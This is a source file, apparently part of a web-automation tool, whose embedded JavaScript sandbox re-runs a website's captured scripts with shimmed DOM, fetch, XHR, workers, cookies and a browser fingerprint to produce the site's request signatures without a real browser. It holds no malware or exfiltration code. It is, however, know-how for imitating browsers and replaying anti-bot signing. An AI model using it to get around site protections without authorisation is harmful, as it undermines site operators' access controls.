//! The signing bridge's runtime: the page's own scripts, run again in a JS sandbox, signing the request.
//!
//! A route with a [`Class::Script`](crate::graph::Class::Script) field asks its transport for the value
//! ([`crate::replay::Fetch::sign_request`]). This is one bridge: it boots the captured scripts against the route's
//! page (with the caller's inputs in the URL, where the page reads what it was asked), lets the page's own code build
//! and sign its call, and reads back the request it would have sent. The headers it set are the answer.
//!
//! Nothing here knows a site. A bundle is scripts; a page is a URL; a signature is whatever the scripts write onto the
//! request they make. Sites whose code needs no more than the environment shimmed here work; one that needs more gets
//! it in the shim, never in a per-site branch.
//!
//! The runtime is a program, like the browser: `SIGNING_PROGRAM` (default `node`), run with the harness below and the
//! bundle on disk. A machine without one answers `None`, and the call goes to the browser as it always did.

use std::collections::HashMap;
use std::process::{Command, Stdio};

use crate::replay::Request;

/// What the page had in front of it when it signed: the two storages, carried on the session ([`crate::mint`] reads
/// them at mint time). A bundle that keeps its signing key or a nonce there reads it here, where it is put back.
#[derive(Clone, Debug, Default, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub struct Storage {
    #[serde(default)]
    pub local: HashMap<String, String>,
    #[serde(default)]
    pub session: HashMap<String, String>,
}

/// How long the page's scripts get to boot and make their call, in milliseconds.
const SETTLE_MS: u64 = 2_000;

/// How long the page's scripts are given to boot before the sandbox reads what they made: the constant, or
/// `UNBROWSE_SIGN_SETTLE_MS` for a page whose bundle is slow to reach its call (measured, not guessed by site).
pub(crate) fn settle_ms() -> u64 {
    std::env::var("UNBROWSE_SIGN_SETTLE_MS").ok().and_then(|v| v.trim().parse().ok()).unwrap_or(SETTLE_MS)
}

/// How long one script may run, in milliseconds: `UNBROWSE_SIGN_SCRIPT_MS`, else two seconds, never longer than the
/// settle window. A script that hangs (a third party's SDK, an ad tag) is cut at this, and the page's own boot goes on:
/// it is not allowed to eat the window the call needs.
fn script_ms() -> u64 {
    std::env::var("UNBROWSE_SIGN_SCRIPT_MS").ok().and_then(|v| v.trim().parse().ok()).unwrap_or(2_000)
}

/// The scripts a walk captured, in the order the page loaded them: (url, body).
pub type Bundle = Vec<(String, String)>;

/// What a script may have of the runtime's bytes and hashes, made inside the context it runs in: the `Buffer`, `crypto`,
/// `require` and named hashes (`md5(text)` and the rest) it returns are that context's own, and only strings cross to
/// the runtime's. A runtime object
/// handed in whole is a way out of the context: its constructor's constructor is the runtime's own `Function`. Both
/// harnesses start with this.
const SHIMS: &str = r#"
// Before any page's or program's code: a script that reaches this `process` signals no other process with it (kill,
// or the debugger's signal) and changes no other's priority. The runtime's permission flags cover neither.
process.kill = undefined; process._kill = undefined; process._debugProcess = undefined; require('os').setPriority = undefined;
const installShims = (context) => {
  const nodeCrypto = require('crypto');
  const quietly = (f) => (...a) => { try { return f(...a); } catch (e) { return null; } };
  // shortcut: this Buffer is from/alloc/concat/isBuffer/byteLength/toString/equals over a Uint8Array; a program that
  // calls more of Node's (readUInt32BE, write, a toString of a part) fails and its call falls back to the browser,
  // add the method then.
  return require('vm').runInContext(`(function (enc, dec, hash, hmac) {
    'use strict';
    const toHex = (b) => { let s = ''; for (let i = 0; i < b.length; i++) s += (b[i] < 16 ? '0' : '') + b[i].toString(16); return s; };
    const known = (v, what) => { if (v === null) throw new TypeError(what); return v; };
    class Buffer extends Uint8Array {
      static from(v, e) {
        if (typeof v !== 'string') return new Buffer(v);
        const hex = known(enc(v, String(e || 'utf8')), 'Unknown encoding: ' + e);
        const b = new Buffer(hex.length / 2);
        for (let i = 0; i < b.length; i++) b[i] = parseInt(hex.substr(i * 2, 2), 16);
        return b;
      }
      static alloc(n) { return new Buffer(n >>> 0); }
      static isBuffer(v) { return v instanceof Buffer; }
      static byteLength(v, e) { return Buffer.from(v, e).length; }
      static concat(list) { let n = 0; for (const b of list) n += b.length; const all = new Buffer(n); let at = 0; for (const b of list) { all.set(b, at); at += b.length; } return all; }
      toString(e, start, end) {
        // A part of the bytes is refused, not answered with the whole: a wrong value would pass for the program's.
        if (start !== undefined || end !== undefined) throw new TypeError('Buffer.toString(encoding, start, end) is not given here');
        return known(dec(toHex(this), String(e || 'utf8')), 'Unknown encoding: ' + e);
      }
      equals(other) { return toHex(this) === toHex(other); }
    }
    const hexOf = (v, e) => (typeof v === 'string' ? known(enc(v, String(e || 'utf8')), 'Unknown encoding: ' + e) : toHex(Buffer.from(v)));
    const digester = (run) => {
      known(run(''), 'Digest method not supported');
      let hex = '';
      const h = { update(v, e) { hex += hexOf(v, e); return h; }, digest(e) { const d = Buffer.from(run(hex), 'hex'); return e ? d.toString(e) : d; } };
      return h;
    };
    const crypto = {
      createHash: (alg) => digester((hex) => hash(String(alg), hex)),
      createHmac: (alg, key) => { const k = hexOf(key); return digester((hex) => hmac(String(alg), k, hex)); },
    };
    const require = (name) => {
      if (name === 'crypto') return crypto;
      if (name === 'buffer') return { Buffer };
      throw new Error('the program may not require ' + name);
    };
    // The primitives a page's own module calls (n.md5(x), base64(x)): a program names them directly.
    const hashed = (alg) => (v) => crypto.createHash(alg).update(String(v)).digest('hex');
    const encoded = (e) => (v) => Buffer.from(String(v), 'utf8').toString(e);
    return {
      Buffer, crypto, require,
      md5: hashed('md5'), sha1: hashed('sha1'), sha256: hashed('sha256'), sha512: hashed('sha512'),
      hmacSha256: (k, v) => crypto.createHmac('sha256', String(k)).update(String(v)).digest('hex'),
      base64: encoded('base64'), base64url: encoded('base64url'), hex: encoded('hex'),
    };
  })`, context)(
    quietly((s, e) => Buffer.from(s, e).toString('hex')),
    quietly((hex, e) => Buffer.from(hex, 'hex').toString(e)),
    quietly((alg, hex) => nodeCrypto.createHash(alg).update(Buffer.from(hex, 'hex')).digest('hex')),
    quietly((alg, key, hex) => nodeCrypto.createHmac(alg, Buffer.from(key, 'hex')).update(Buffer.from(hex, 'hex')).digest('hex')),
  );
};
"#;

/// The JavaScript that boots a bundle and reports the request the page's code makes. It is the sandbox: the page sees
/// a window, a location, storage, timers, a fetch that records instead of sending, and an XHR that does the same.
const HARNESS: &str = r#"
const fs = require('fs');
const vm = require('vm');
const spec = JSON.parse(fs.readFileSync(process.argv[2], 'utf8'));
// A real DOM (`UNBROWSE_DOM_MODULE`, the path to a module exporting `Window`; else the node's own durable install): a
// page's framework mounts only on a DOM that is one, and the hand-built shim is not. Optional: without either the shim
// runs. The fallback is what keeps a wipe of the temporary directory from quietly changing how every page boots.
let HD = null;
// `shim` is how a caller asks for the hand-built shim even where a DOM is installed: the unit tests are written against
// it (its canvas has a WebGL answer, a DOM library's does not), and a bank run may want the same.
const shimOnly = process.env.UNBROWSE_DOM_MODULE === 'shim';
const domPaths = shimOnly ? [] : [process.env.UNBROWSE_DOM_MODULE, ((process.env.HOME || '') + '/.unbrowse/dom/node_modules/happy-dom')].filter(Boolean);
for (const path of domPaths) {
  try { HD = require(path); break; }
  catch (e) {
    // Silent degradation was the bug: a DOM that isn't there leaves the hand-built shim, and a framework page
    // (jQuery, a polyfill) fails in ways that look like the engine's. Say it, for the path that was configured; a
    // fallback that is simply not installed says nothing.
    if (path === process.env.UNBROWSE_DOM_MODULE) {
      try { process.stderr.write('[sign] the DOM module at ' + path + ' did not load (' + String((e && e.message) || e) + '); the page boots on the shim, which framework pages do not mount on\n'); } catch (_) {}
    }
    HD = null;
  }
}
// A runtime takes its own time to start (a loaded machine, a cold module cache): the parent waits for this mark before
// it starts the clock, so a slow start is not read as a page that said nothing. The mark is an empty first line of the
// answer itself: the child is given no file it may write.
try { process.stdout.write('\n'); } catch (e) {}
const scripts = JSON.parse(fs.readFileSync(process.argv[3], 'utf8'));
// The page's own code, as the route carries it, by absolute address: a chunk the page loads again that is already
// here runs from the route instead of being fetched again. A browser reads its cache between calls; so does a call.
const carried = new Map();
for (const s of scripts) { try { carried.set(new URL(s.url, spec.pageUrl).href, s.body); } catch (e) { carried.set(String(s.url), s.body); } }
const out = [];
let errors = 0;
const errs = [];
// What the page asked the document for by id, and what it got: the lookup that found an empty element is a page
// reading state the walk did not carry, and the one that found nothing is markup past the route's page.
const lookups = [];
// The answer is written once the page has been quiet for the settle window, or at the hard cap: a page that signs a
// moment late is still read, and one that never settles cannot hold the call.
let settleTimer = null;
// The scripts the page's own runtime resolved for this signing: the document's boot set, and every chunk or module a
// loader asked for. A route can keep only what the call touched, and a generator can see the module list it is in.
const used = [];
const noteUsed = (url) => { try { if (used.indexOf(url) < 0) used.push(url); } catch (e) {} };
const done = () => { let values = []; try { values = (typeof g !== 'undefined' && g.__ub_values) ? g.__ub_values : []; } catch (e) {} let global; try { if (spec.readGlobal) { const v = g[spec.readGlobal]; global = v == null ? '' : String(v); } } catch (e) { global = ''; } let cookies = []; try { cookies = Array.from(jar.entries()); } catch (e) {} if (process.env.UNBROWSE_SIGN_DEBUG) { try { const uniq = Array.from(new Set(typeof descMissing !== 'undefined' ? descMissing : [])); process.stderr.write('[desc] ' + uniq.join(' ') + '\n'); } catch (e) {} } process.stdout.write(JSON.stringify({ requests: out, errors, errs, lookups, modules: used, values, global, cookies, targets: spec.targets || [], seen: Array.from(targetSeen) })); process.exit(0); };
// The call(s) the route asks about: once the page has made them all, a short grace is enough. A call after that is
// not the signature this boot was for, and waiting the whole quiet window for it is time the caller pays. The window
// is armed in many places (a fetch in flight, a chunk, the page's own answer); every arm reads this, so no later
// fetch can put the full window back after the targets are in.
const targets = (spec.targets || []).map((t) => ({ method: String(t.method || 'GET').toUpperCase(), path: String(t.path || '') }));
const targetSeen = new Set();
const pathOf = (u) => { const s = String(u || ''); try { return new URL(s, spec.pageUrl).pathname; } catch (e) { return s.split('?')[0]; } };
const quiet = () => (targets.length && targets.every((t) => targetSeen.has(t.method + ' ' + t.path)) ? Math.min(400, Number(spec.settleMs) || 0) : spec.settleMs);
const arm = () => { if (settleTimer) clearTimeout(settleTimer); settleTimer = setTimeout(done, quiet()); };
// A reader's nudge: the browser's own walk scrolls to the end and presses "show more"; a page that lazy-loads on
// scroll or on the viewport makes its call then. This DOM has no layout, so the scroll is the event, not the geometry.
const readerNudge = () => {
  try { const h = (g.document && g.document.documentElement && g.document.documentElement.scrollHeight) || 0; g.scrollTo(0, h); } catch (e) {}
  const Event = g.Event || function (type) { return { type: type }; };
  for (const target of [g, g.document]) { try { if (target && target.dispatchEvent) target.dispatchEvent(new Event('scroll')); } catch (e) {} }
  try { g.dispatchEvent(new Event('resize')); } catch (e) {}
};
const noteTarget = (url, method) => {
  if (!targets.length) return;
  targetSeen.add(String(method || 'GET').toUpperCase() + ' ' + pathOf(url));
  arm();
};
// A page's own code throws: in a promise it never awaited, in a timer, in a callback. That is the page's business, not
// the end of the answer — the call it already made, or makes after, is still the page's.
// What went wrong and where, from the page's own point of view: the message, then the deepest frames that name a
// bundle the page loaded (a runtime's own frames say nothing about the page).
const why = (e) => {
  const head = String((e && e.message) || e).slice(0, 200);
  // The frames that name a script and a place in it: a bundle is one long line, so the runtime's source excerpt is
  // the whole bundle and says nothing. A `at fn (url:line:col)` is what locates the read.
  const frames = String((e && e.stack) || '').split('\n').map((l) => l.trim()).filter((l) => l.indexOf('at ') === 0).map((l) => l.slice(3)).slice(0, 5);
  return (head + (frames.length ? ' @ ' + frames.join(' | ') : '')).slice(0, 900);
};
const oops = (what) => (e) => {
  errors += 1;
  if (errs.length < 8) errs.push(what + ': ' + why(e));
  arm();
};
process.on('uncaughtException', oops('uncaught'));
process.on('unhandledRejection', oops('rejected'));
const text = (v) => (typeof v === 'string' ? v : v == null ? '' : String(v));
const headersOf = (h) => {
  const o = {};
  if (!h) return o;
  if (typeof h.forEach === 'function' && !Array.isArray(h)) { h.forEach((v, k) => { o[k] = v; }); return o; }
  if (Array.isArray(h)) { for (const [k, v] of h) o[k] = v; return o; }
  for (const k of Object.keys(h)) o[k] = text(h[k]);
  return o;
};
const record = (url, init) => {
  init = init || {};
  out.push({ url: text(url), method: text(init.method || 'GET').toUpperCase(), headers: headersOf(init.headers), body: init.body == null ? null : text(init.body) });
  arm();
  noteTarget(url, init.method);
};
const response = () => ({ ok: true, status: 200, headers: { get: () => null, forEach: () => {} }, body: streamOf('{}'), bodyUsed: false, text: async () => '{}', json: async () => ({}), clone() { return this; } });
class XHR {
  constructor() { this._h = {}; this._rh = []; this._u = ''; this._m = 'GET'; this._b = null; this.readyState = 0; this.status = 200; this.statusText = ''; this.responseText = '{}'; this.response = '{}'; this.responseType = ''; this.responseURL = ''; this.timeout = 0; this.withCredentials = false; this.upload = { addEventListener() {}, removeEventListener() {} }; this.onreadystatechange = null; this.onload = null; this.onerror = null; this.onabort = null; this.ontimeout = null; this.onprogress = null; }
  open(m, u) { this._m = m; this._u = u; }
  setRequestHeader(k, v) { this._h[k] = v; }
  send(b) {
    this._b = b == null ? null : b;
    record(this._u, { method: this._m, headers: this._h, body: this._b });
    // The same data layer a fetch sees: an answer the walk recorded is the answer this call already has.
    let abs = String(this._u);
    try { abs = new URL(abs, spec.pageUrl).href; } catch (e) {}
    const said = answered(abs);
    if (said) { this.status = said.status; this.responseText = said.body; this.response = said.body; this._rh = [['content-type', said.mime || 'application/json']]; }
    else if (spec.line) {
      const self = this;
      if (settleTimer) clearTimeout(settleTimer);
      bridge({ method: text(this._m || 'GET').toUpperCase(), url: abs, headers: this._h, body: this._b })
        .then((r) => { if (r && r.status) { self.status = r.status; self.responseText = r.body || ''; self.response = r.body || ''; self._rh = (r.headers || []).slice(); } })
        .finally(() => { arm(); self.readyState = 4; if (self.onreadystatechange) self.onreadystatechange(); if (self.onload) self.onload(); });
      return;
    }
    this.readyState = 4;
    if (this.onreadystatechange) this.onreadystatechange();
    if (this.onload) this.onload();
  }
  // What a page reads off the answer itself: a tracker's id header, a request it aborts.
  getResponseHeader(k) { const n = String(k).toLowerCase(); const h = this._rh.find(([a]) => String(a).toLowerCase() === n); return h ? h[1] : null; }
  getAllResponseHeaders() { return this._rh.map(([a, b]) => a + ': ' + b).join('\r\n'); }
  abort() { this._aborted = true; }
  addEventListener(t, f) { if (t === 'readystatechange') this.onreadystatechange = f; if (t === 'load') this.onload = f; if (t === 'error') this.onerror = f; }
}
// A page's interceptor wraps the answer's properties by descriptor (`Object.getOwnPropertyDescriptor(XMLHttpRequest
// .prototype, 'response').get`), which finds nothing when they are plain fields on each instance — and the tracker
// throws before the page's own modules run. They are accessors on the prototype here, over the same fields.
for (const name of ['readyState', 'status', 'statusText', 'responseText', 'response', 'responseURL', 'responseType', 'timeout', 'withCredentials', 'upload', 'onreadystatechange', 'onload', 'onerror', 'onabort', 'ontimeout', 'onprogress']) {
  if (Object.getOwnPropertyDescriptor(XHR.prototype, name)) continue;
  Object.defineProperty(XHR.prototype, name, {
    configurable: true,
    enumerable: true,
    get() { return this['_' + name]; },
    set(v) { this['_' + name] = v; },
  });
}
const F = spec.fingerprint || {};
// A page's code often starts its work on the page events, not at parse: keep the listeners and fire them, in the
// order a browser does (DOMContentLoaded, then load).
const listeners = {};
const fire = (type) => {
  const e = { type };
  const l = listeners[type];
  if (l) for (const f of l.slice()) { try { f(e); } catch (_) {} }
};
// The page's own network: a fetch it makes while signing is answered by the node (its session, its transport, its
// rule), never by this process, so the request leaves as the client the token is bound to. The ask is a line of this
// process's own answer, which the node reads as it is written, and the node's reply a line on its stdin: this process
// opens no socket, and is given no network to open one on.
const waiting = new Map();
let asks = 0;
if (spec.line) {
  let buf = '';
  process.stdin.setEncoding('utf8');
  process.stdin.on('data', (d) => {
    buf += d;
    for (let i = buf.indexOf('\n'); i >= 0; i = buf.indexOf('\n')) {
      let v = null; try { v = JSON.parse(buf.slice(0, i)); } catch (e) {}
      buf = buf.slice(i + 1);
      const finish = v && waiting.get(v.id);
      if (finish) finish(v);
    }
  });
}
const bridge = (r) => new Promise((resolve) => {
  if (!spec.line) { resolve(null); return; }
  const id = ++asks;
  // A slow answer is not a failed one: the parent's own deadline bounds the run.
  // A lazily loaded chunk may be hundreds of kilobytes over a fresh TLS handshake: give the line the settle budget,
  // not four seconds, or a chunk the page needs reads as a failed load.
  const timer = setTimeout(() => finish(null), Math.max(10000, Number(spec.settleMs) || 0));
  const finish = (v) => { if (waiting.delete(id)) { clearTimeout(timer); resolve(v); } };
  waiting.set(id, finish);
  try { process.stdout.write(JSON.stringify(Object.assign({ ask: id }, r)) + '\n'); } catch (e) { finish(null); }
});
// A response a page's streaming reader can read: the body as a ReadableStream of one chunk, as a fetch's response is.
// A server-sent-events call (`FlightListSearchSSE`) reads `response.body.getReader()`; without a body the page stops at
// the stream and never makes the call that follows it (the middle search built from the stream).
const streamOf = (text) => {
  try {
    const bytes = new TextEncoder().encode(String(text == null ? '' : text));
    return new ReadableStream({ start(c) { try { c.enqueue(bytes); } catch (e) {} c.close(); } });
  } catch (e) { return null; }
};
const responseOf = (r) => {
  const h = new Map((r && r.headers) || []);
  const body = (r && r.body) || '';
  // A response that carries an event stream says so: a page's SSE reader checks the content-type before it reads, and a
  // bridge answer that lost the header would stop it at the stream. The body says what it is.
  if (!h.has('content-type')) {
    const t = String(body).replace(/^\s+/, '');
    h.set('content-type', /^(data|event|id|retry):/m.test(t) || /\n\ndata:/.test(t) ? 'text/event-stream' : (t.startsWith('{') || t.startsWith('[') ? 'application/json' : 'text/plain'));
  }
  return { ok: !!(r && r.status >= 200 && r.status < 300), status: (r && r.status) || 0,
    headers: { get: (k) => (h.has(String(k).toLowerCase()) ? h.get(String(k).toLowerCase()) : null), forEach: (f) => h.forEach((v, k) => f(v, k)) },
    body: streamOf(body), bodyUsed: false,
    arrayBuffer: async () => new TextEncoder().encode(body).buffer,
    text: async () => body, json: async () => JSON.parse(body || '{}'), clone() { return this; } };
};
// A bundle's lazily loaded chunk: fetched from the node (the same line as its fetch), run in this context, and its
// new globals handed back as the module's namespace. A chunk written as a browser script (webpack, UMD, a vite
// classic chunk) registers what it exports on `self`; this is the loader for those. While a chunk is in flight the
// answer stays open: a slow chunk is not a page that said nothing.
const doImport = async (what) => {
  try { noteUsed(String(what)); } catch (e) {}
  if (settleTimer) clearTimeout(settleTimer);
  try { return await chunk(what); } finally { arm(); }
};
const chunk = async (what) => {
  let abs = String(what);
  try { abs = new URL(abs, spec.pageUrl).href; } catch (e) {}
  noteUsed(abs);
  let src = carried.get(abs);
  if (src == null) {
    const r = await bridge({ method: 'GET', url: abs, headers: {}, body: null });
    if (!r || !r.status) {
      try { console.error('unbrowse: chunk ' + abs + ' failed: ' + ((r && r.error) || 'no answer')); } catch (e) {}
      throw new Error('import failed: ' + what);
    }
    src = String(r.body || '');
  }
  const before = {};
  for (const k of Object.keys(g)) before[k] = true;
  try {
    const body = src.replace(/\bimport\s*\(/g, '__ubImport(').replace(/\bimport\.meta\b/g, '__ubMeta');
    vm.runInContext(body, g, { filename: abs, timeout: spec.scriptMs });
  } catch (e) {
    try { console.error('unbrowse: chunk threw ' + abs + ': ' + ((e && e.message) || e)); } catch (_) {}
    // An ES module cannot run as a script; evaluate it as one, its dependencies linked through the same line.
    if (!/export|import|module/i.test(String(e && e.message))) throw new Error('import: ' + (e && e.message ? e.message : e));
    const mod = await loadModule(abs, src);
    return mod.namespace;
  }
  const ns = {};
  for (const k of Object.keys(g)) if (!before[k]) ns[k] = g[k];
  return ns;
};
// An ES module chunk: fetched the same way, evaluated as a module with its own dependencies linked through the line.
const moduleCache = new Map();
const loadModule = async (abs, src) => {
  noteUsed(abs);
  if (moduleCache.has(abs)) return moduleCache.get(abs);
  // A module graph's side-effect import of a chunk that declares no import or export is a classic script: a bundler's
  // shared vendor chunk keeps its bindings as globals, and running it with a module's own scope leaves them undefined
  // (Etsy's jQuery read its document alias as `p` where the chunk expected the shared global). A real module — one
  // with a static import or export — keeps its own scope.
  const realModule = /(^|[;}])\s*(import\s*[\{\(]|import\s+[A-Za-z_$]|export\s*[\{\(]|export\s+[A-Za-z_$])/.test(String(src));
  if (!realModule) {
    vm.runInContext(String(src), g, { filename: abs, timeout: spec.scriptMs });
    const seen = { namespace: {} };
    moduleCache.set(abs, seen);
    arm();
    return seen;
  }
  if (settleTimer) clearTimeout(settleTimer);
  if (typeof vm.SourceTextModule !== 'function') throw new Error('import: this runtime has no module support');
  // A module's dependency is the route's own script when the route carries it: the linker asks for it by name, and a
  // carried body answers without a line to the site. Fetching each one over the bridge made a hundred-chunk graph
  // take longer to link than the answer's whole budget (Etsy's boot never finished).
  const heldModule = async (specifier, base) => {
    let dep = String(specifier);
    try { dep = new URL(specifier, base).href; } catch (e) {}
    const held = carried.get(dep);
    if (held != null) return loadModule(dep, held);
    // A module the route does not carry is asked of the site. When that answer is not a file, the specifier and the
    // base that resolved to it are the only way to tell a stale carried page from a wrong resolution.
    if (process.env.UNBROWSE_SIGN_DEBUG) {
      try {
        const pb = carried.get(String(base));
        process.stderr.write('[module] ' + String(specifier) + ' from ' + String(base) + (pb != null ? ' [carried]' : ' [asked]') + ' -> ' + dep + (held != null ? ' (carried)' : ' (asked)') + '\n');
      } catch (e) {}
    }
    const r = await bridge({ method: 'GET', url: dep, headers: {}, body: null });
    if (!r || !r.status) throw new Error('import: ' + dep);
    return loadModule(dep, r.body);
  };
  // A specifier is resolved against the module that declared it. `link` and `importModuleDynamically` both say which
  // module that is (the referencing module); the captured `abs` is the module being loaded, which is the same thing
  // only while one module links at a time. Etsy's ESM graph asked for a chunk under a sibling's path because a
  // concurrently linking module's specifier was resolved against this one.
  const referrer = (r) => (r && r.identifier) || abs;
  const mod = new vm.SourceTextModule(src, {
    identifier: abs,
    context: g,
    initializeImportMeta: (meta) => { meta.url = abs; },
    importModuleDynamically: async (specifier, r) => heldModule(specifier, referrer(r)),
  });
  moduleCache.set(abs, mod);
  await mod.link((specifier, r) => heldModule(specifier, referrer(r)));
  await mod.evaluate();
  arm();
  return mod;
};

// A worker: its own global (no DOM, its own messages), the same line to the node, so the calls it makes are the
// page's. Messages wait until it has loaded.
class UbWorker {
  constructor(url) {
    let abs = String(url && url.href ? url.href : url);
    try { abs = new URL(abs, spec.pageUrl).href; } catch (e) {}
    this._onmessage = null;
    this._mainQueue = [];
    this._queue = [];
    this._ctx = null;
    this._dead = false;
    this.onerror = null;
    // A shared worker's half is its `port`: the same messages, the same way, so code that waits on `port.onmessage`
    // works as it would in a browser.
    const w = this;
    this.port = {
      postMessage: (m) => w.postMessage(m),
      start: noop,
      close: () => w.terminate(),
      get onmessage() { return w._onmessage; },
      set onmessage(f) { w._onmessage = f; const q = w._mainQueue; w._mainQueue = []; for (const m of q) w._deliverMain(m); },
      addEventListener: (t, f) => { if (t === 'message') this.onmessage = f; },
    };
    this._load(abs);
  }
  get onmessage() { return this._onmessage; }
  set onmessage(f) {
    this._onmessage = f;
    const q = this._mainQueue; this._mainQueue = [];
    for (const m of q) this._deliverMain(m);
  }
  async _load(abs) {
    // A worker's own script is in flight: the page is working, not quiet.
    if (settleTimer) clearTimeout(settleTimer);
    let r = null;
    try { r = await bridge({ method: 'GET', url: abs, headers: {}, body: null }); } finally { arm(); }
    if (!r || !r.status) { this._dead = true; return; }
    const ctx = Object.create(null);
    Object.assign(ctx, {
      self: null, console: g.console, setTimeout, clearTimeout, setInterval: g.setInterval, clearInterval,
      queueMicrotask, URL, URLSearchParams, TextEncoder, TextDecoder, atob, btoa, crypto: g.crypto,
      performance: g.performance, navigator: g.navigator, location: g.location, fetch: doFetch,
      XMLHttpRequest: g.XMLHttpRequest, WebAssembly, OffscreenCanvas: g.OffscreenCanvas, Intl,
      postMessage: (m) => this._toMain(m), onmessage: null,
      addEventListener: (t, f) => { if (t === 'message') ctx.onmessage = (e) => f(e); },
    });
    ctx.self = ctx; ctx.globalThis = ctx;
    vm.createContext(ctx);
    this._ctx = ctx;
    // A worker's other half is importScripts, which is synchronous while the line to the node is not. So the scripts a
    // worker names — the literals its body passes — are fetched before the body runs, and run at the moment it calls
    // for them, once each, in the order it asks. A URL the page computes rather than writes is the one case this
    // cannot serve, and it says so by name instead of failing anonymously.
    const imports = new Map();
    const ran = new Set();
    // The literal URLs a script names to importScripts: the shape a worker's loader is written in.
    const named = (src) => {
      const out = [];
      const call = /importScripts\s*\(([^)]*)\)/g;
      let m;
      while ((m = call.exec(src))) {
        const lit = /(['"])((?:(?!\1).)*)\1/g;
        let a;
        while ((a = lit.exec(m[1]))) out.push(a[2]);
      }
      return out;
    };
    // Fetch what the body names, and what those name, so the synchronous calls have somewhere to read from.
    const fetchNamed = async (src, base, depth) => {
      for (const u of named(src)) {
        let dep = String(u);
        try { dep = new URL(dep, base).href; } catch (e) { continue; }
        if (imports.has(dep)) continue;
        let rr = null;
        if (settleTimer) clearTimeout(settleTimer);
        try { rr = await bridge({ method: 'GET', url: dep, headers: {}, body: null }); } finally { arm(); }
        if (!rr || !rr.status) { imports.set(dep, null); continue; }
        const body = String(rr.body || '');
        imports.set(dep, body);
        if (depth > 0 && body.indexOf('importScripts') >= 0) await fetchNamed(body, dep, depth - 1);
      }
    };
    const runImport = (dep) => {
      const src = imports.get(dep);
      if (src == null) throw new Error('importScripts: ' + dep);
      if (ran.has(dep)) return;
      ran.add(dep);
      vm.runInContext(src, ctx, { filename: dep, timeout: spec.scriptMs });
    };
    ctx.importScripts = (...urls) => {
      for (const u of urls) {
        let dep = String(u && u.href ? u.href : u);
        try { dep = new URL(dep, abs).href; } catch (e) {}
        if (!imports.has(dep)) throw new Error('importScripts: ' + dep + ' is not a literal this worker named');
        runImport(dep);
      }
    };
    const body = String(r.body || '');
    try { await fetchNamed(body, abs, 3); } catch (e) { this._dead = true; return; }
    try { vm.runInContext(body, ctx, { filename: abs, timeout: spec.scriptMs }); }
    catch (e) { this._dead = true; return; }
    const q = this._queue; this._queue = [];
    for (const m of q) this._deliver(m);
  }
  _deliver(m) { if (!this._dead && this._ctx && typeof this._ctx.onmessage === 'function') this._ctx.onmessage({ data: m }); }
  _deliverMain(m) { if (typeof this._onmessage === 'function') this._onmessage({ data: m }); }
  _toMain(m) { if (typeof this._onmessage === 'function') this._deliverMain(m); else this._mainQueue.push(m); }
  postMessage(m) { if (this._ctx) this._deliver(m); else this._queue.push(m); }
  terminate() { this._dead = true; this._ctx = null; }
}

// The answers the walk's page read: its own config, a locale table, a bootstrap. A bundle's start-up asks for them
// again, and the route already holds what the site said — so the data layer answers first, with no network and no page,
// and a host the walk never answered goes on to the line (or nowhere, when this run has no line).
const answers = spec.answers || [];
const answered = (abs) => {
  const exact = answers.find((a) => a.url === abs);
  if (exact) return exact;
  let p = abs, q = abs;
  try { const u = new URL(abs); p = u.pathname; q = u.pathname + u.search; } catch (e) {}
  return answers.find((a) => { try { const u = new URL(a.url); return u.pathname + u.search === q; } catch (e) { return false; } })
    || answers.find((a) => { try { return new URL(a.url).pathname === p; } catch (e) { return false; } });
};
const doFetch = async (input, init) => {
  const url = typeof input === 'object' && input && input.url ? input.url : input;
  const i = init || (typeof input === 'object' ? { method: input.method, headers: input.headers, body: input.body } : {});
  record(url, i);
  let abs = String(url);
  try { abs = new URL(String(url), spec.pageUrl).href; } catch (e) {}
  const said = answered(abs);
  if (said) return responseOf({ status: said.status, body: said.body, headers: [['content-type', said.mime || 'application/json']] });
  if (spec.line) {
    // A call in flight is a page still working: the answer stays open until the node has answered it.
    if (settleTimer) clearTimeout(settleTimer);
    const r = await bridge({ method: text(i.method || 'GET').toUpperCase(), url: abs, headers: headersOf(i.headers), body: i.body == null ? null : text(i.body) });
    arm();
    if (r && r.status) return responseOf(r);
  }
  return response();
};
const store = (seed) => {
  const m = new Map(Object.entries(seed || {}));
  return { getItem: (k) => (m.has(k) ? m.get(k) : null), setItem: (k, v) => void m.set(k, text(v)), removeItem: (k) => void m.delete(k), clear: () => m.clear(), key: (i) => Array.from(m.keys())[i] ?? null, get length() { return m.size; } };
};
const loc = (u) => { const x = new URL(u); return { href: x.href, origin: x.origin, protocol: x.protocol, host: x.host, hostname: x.hostname, port: x.port, pathname: x.pathname, search: x.search, hash: x.hash, toString() { return x.href; } }; };
const noop = () => {};
// The page's own cookie jar: what it was sent, and whatever it writes back (a nonce a bundle keeps there).
const jar = new Map();
String(spec.cookies || '').split(';').forEach((p) => { const i = p.indexOf('='); if (i > 0) jar.set(p.slice(0, i).trim(), p.slice(i + 1).trim()); });
const cookieOf = (d) => ({
  get cookie() { return Array.from(jar.entries()).map(([k, v]) => k + '=' + v).join('; '); },
  set cookie(v) { const s = String(v).split(';')[0]; const i = s.indexOf('='); if (i > 0) jar.set(s.slice(0, i).trim(), s.slice(i + 1).trim()); },
});
const nudge = (d) => Object.defineProperty(d, 'cookie', { configurable: true, get: () => cookieOf(d).cookie, set: (v) => { cookieOf(d).cookie = v; } });
// The page as the walk saw it: enough of a DOM for a bundle that reads a `<meta>` token, a config `<script>`, or an
// input's value to find what the page had. Tags and attributes only; nothing renders. A selector names a tag, an id,
// or an attribute — the shapes a page's own signing code uses to fetch what it signs with.
const tags = [];
const parseTags = (src) => {
  let i = 0;
  const lower = src.toLowerCase();
  while (i < src.length) {
    const at = src.indexOf('<', i);
    if (at < 0) break;
    if (src.startsWith('<!--', at)) { const e = src.indexOf('-->', at); i = e < 0 ? src.length : e + 3; continue; }
    const c = src[at + 1] || '';
    if (c === '!' || c === '?' || c === '/') { const e = src.indexOf('>', at); i = e < 0 ? src.length : e + 1; continue; }
    const e = src.indexOf('>', at);
    if (e < 0) break;
    const inner = src.slice(at + 1, e);
    const m = inner.match(/^([a-zA-Z][-a-zA-Z0-9]*)/);
    if (!m) { i = e + 1; continue; }
    const tag = m[1].toLowerCase();
    const attrs = {};
    const re = /([a-zA-Z_:][-a-zA-Z0-9_:.]*)\s*=\s*("([^"]*)"|'([^']*)'|([^\s"'>]+))/g;
    let a;
    while ((a = re.exec(inner))) attrs[a[1].toLowerCase()] = a[3] !== undefined ? a[3] : a[4] !== undefined ? a[4] : a[5];
